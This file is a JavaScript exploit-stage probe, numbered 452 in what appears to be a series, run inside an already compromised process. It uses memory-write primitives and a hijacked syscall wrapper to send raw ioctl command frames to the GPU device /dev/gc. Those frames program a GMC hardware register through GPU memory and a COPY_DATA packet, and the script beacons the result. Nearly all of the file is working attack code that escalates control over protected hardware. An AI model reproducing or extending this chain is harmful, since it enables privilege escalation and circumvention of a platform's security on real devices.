// probe452 — program a GMC register from GPU memory, bypassing the one-shot
// 0x226e scratch. probe451: the first WRITE_DATA to 0x226e works, later ones are
// dropped, so multi-register programming via the scratch fails.
// Fix: write the value to GPU VA 0xf800144000 (proven writable/readable in
// probe355), then COPY_DATA src_sel=2 (TC/L2 memory) -> register 0x2985.
// Rounds: 0 open | 1 write GPU mem | 2 copy mem->0x2985 | 3 copy 0x2985->0x226e |
//         4 read | 5 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const TGT_LO = 0x00144000, TGT_HI = 0x000000f8; // 0xf800144000
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let wmem = -2, wcopy = -2, wread = -2, val = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function writeframe(value) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0001000); write32(F + 0x3c, 0);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00000200); // dst_sel=2 TC/L2
  write32(F + 0x0c, TGT_LO);
  write32(F + 0x10, TGT_HI);
  write32(F + 0x14, value);
  write32(F + 0x18, 0xc0001000); write32(F + 0x1c, 0);
}
function copytc_reg(dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // src_sel=2 TC/L2, dst_sel=0 register, WR_CONFIRM
  write32(F + 0x10, TGT_LO);
  write32(F + 0x14, TGT_HI);
  write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function copy_reg(src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0);
  write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { writeframe(0x1C00); return [FR('wm'), RD('wf'), CL('wc'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copytc_reg(0x2985); return [FR('cm'), RD('cf'), CL('cc'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { copy_reg(0x2985, 0x226e); return [FR('cr'), RD('rf'), CL('rc'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) return [RD('r4'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 1) { wmem = n(v[1]); return false; }
  if (R === 2) { wcopy = n(v[1]); return false; }
  if (R === 3) { wread = n(v[1]); return false; }
  if (R === 4) { val = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P452', `val=0x${val.toString(16)}|w=${wmem},${wcopy},${wread}|ok=${val === 0x1C00 ? 1 : 0}`); return false; }
  return false;
}
function poc_finish() {}
